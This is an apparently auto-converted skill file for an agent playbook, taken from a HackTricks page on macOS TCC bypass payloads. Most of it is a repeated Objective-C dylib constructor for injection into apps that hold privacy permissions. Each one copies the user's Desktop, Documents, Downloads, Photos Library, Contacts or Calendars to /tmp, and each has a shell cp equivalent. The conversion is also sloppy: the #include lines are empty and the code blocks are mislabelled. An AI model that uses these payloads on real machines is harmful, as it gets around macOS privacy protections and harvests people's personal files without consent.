---
id: challenge-macos-tcc-payloads-b450b6
name: macOS TCC Payloads
description: Entitlement: None TCC: kTCCServiceSystemPolicyDesktopFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Desktop to /tmp/desktop. {% tab title="Shell" %} Copy $HOME/Desktop to /tmp/desktop. {% endtabs %}
category: forensics
triggers: [macos tcc payloads, network_forensics, unknown, macos, tcc, payloads]
tools: [file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-41e672f8d13f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# macOS TCC Payloads

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-41e672f8d13f.json` (`TECH-7F19388E6A0AFEF9`)
**Source validation:** `imported`

## When to use

- macOS TCC Payloads
- network_forensics
- Unknown

## Steps

### 1. Desktop

Entitlement: None TCC: kTCCServiceSystemPolicyDesktopFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Desktop to /tmp/desktop. {% tab title="Shell" %} Copy $HOME/Desktop to /tmp/desktop. {% endtabs %}

```bash
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Desktop"];
    NSString *tmpPhotosPath = @"/tmp/desktop";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### 2. Desktop (command 2)

Entitlement: None TCC: kTCCServiceSystemPolicyDesktopFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Desktop to /tmp/desktop. {% tab title="Shell" %} Copy $HOME/Desktop to /tmp/desktop. {% endtabs %}

```bash
cp -r "$HOME/Desktop" "/tmp/desktop"
```

### 3. Documents

Entitlement: None TCC: kTCCServiceSystemPolicyDocumentsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Documents to /tmp/documents. {% tab title="Shell" %} Copy $HOME/Documents to /tmp/documents. {% endtabs %}

```bash
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    NSString *tmpPhotosPath = @"/tmp/documents";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### 4. Documents (command 2)

Entitlement: None TCC: kTCCServiceSystemPolicyDocumentsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Documents to /tmp/documents. {% tab title="Shell" %} Copy $HOME/Documents to /tmp/documents. {% endtabs %}

```bash
cp -r "$HOME/Documents" "/tmp/documents"
```

### 5. Downloads

Entitlement: None TCC: kTCCServiceSystemPolicyDownloadsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Downloads to /tmp/downloads. {% tab title="Shell" %} Copy $HOME/Dowloads to /tmp/downloads. {% endtabs %}

```bash
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Downloads"];
    NSString *tmpPhotosPath = @"/tmp/downloads";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### 6. Downloads (command 2)

Entitlement: None TCC: kTCCServiceSystemPolicyDownloadsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Downloads to /tmp/downloads. {% tab title="Shell" %} Copy $HOME/Dowloads to /tmp/downloads. {% endtabs %}

```bash
cp -r "$HOME/Downloads" "/tmp/downloads"
```

### 7. Photos Library

Entitlement: com.apple.security.personal-information.photos-library TCC: kTCCServicePhotos {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% tab title="Shell" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% endtabs %}

```bash
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Pictures/Photos Library.photoslibrary"];
    NSString *tmpPhotosPath = @"/tmp/photos";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### 8. Photos Library (command 2)

Entitlement: com.apple.security.personal-information.photos-library TCC: kTCCServicePhotos {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% tab title="Shell" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% endtabs %}

```bash
cp -r "$HOME/Pictures/Photos Library.photoslibrary" "/tmp/photos"
```

### 9. Contacts

Entitlement: com.apple.security.personal-information.addressbook TCC: kTCCServiceAddressBook {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% tab title="Shell" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% endtabs %}

```bash
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Application Support/AddressBook"];
    NSString *tmpPhotosPath = @"/tmp/contacts";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### 10. Contacts (command 2)

Entitlement: com.apple.security.personal-information.addressbook TCC: kTCCServiceAddressBook {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% tab title="Shell" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% endtabs %}

```bash
cp -r "$HOME/Library/Application Support/AddressBook" "/tmp/contacts"
```

### 11. Calendar

Entitlement: com.apple.security.personal-information.calendars TCC: kTCCServiceCalendar {% tabs %} {% tab title="ObjectiveC" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% tab title="Shell" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% endtabs %}

```bash
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Calendars/"];
    NSString *tmpPhotosPath = @"/tmp/calendars";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### 12. Calendar (command 2)

Entitlement: com.apple.security.personal-information.calendars TCC: kTCCServiceCalendar {% tabs %} {% tab title="ObjectiveC" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% tab title="Shell" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% endtabs %}

```bash
cp -r "$HOME/Library/Calendars" "/tmp/calendars"
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
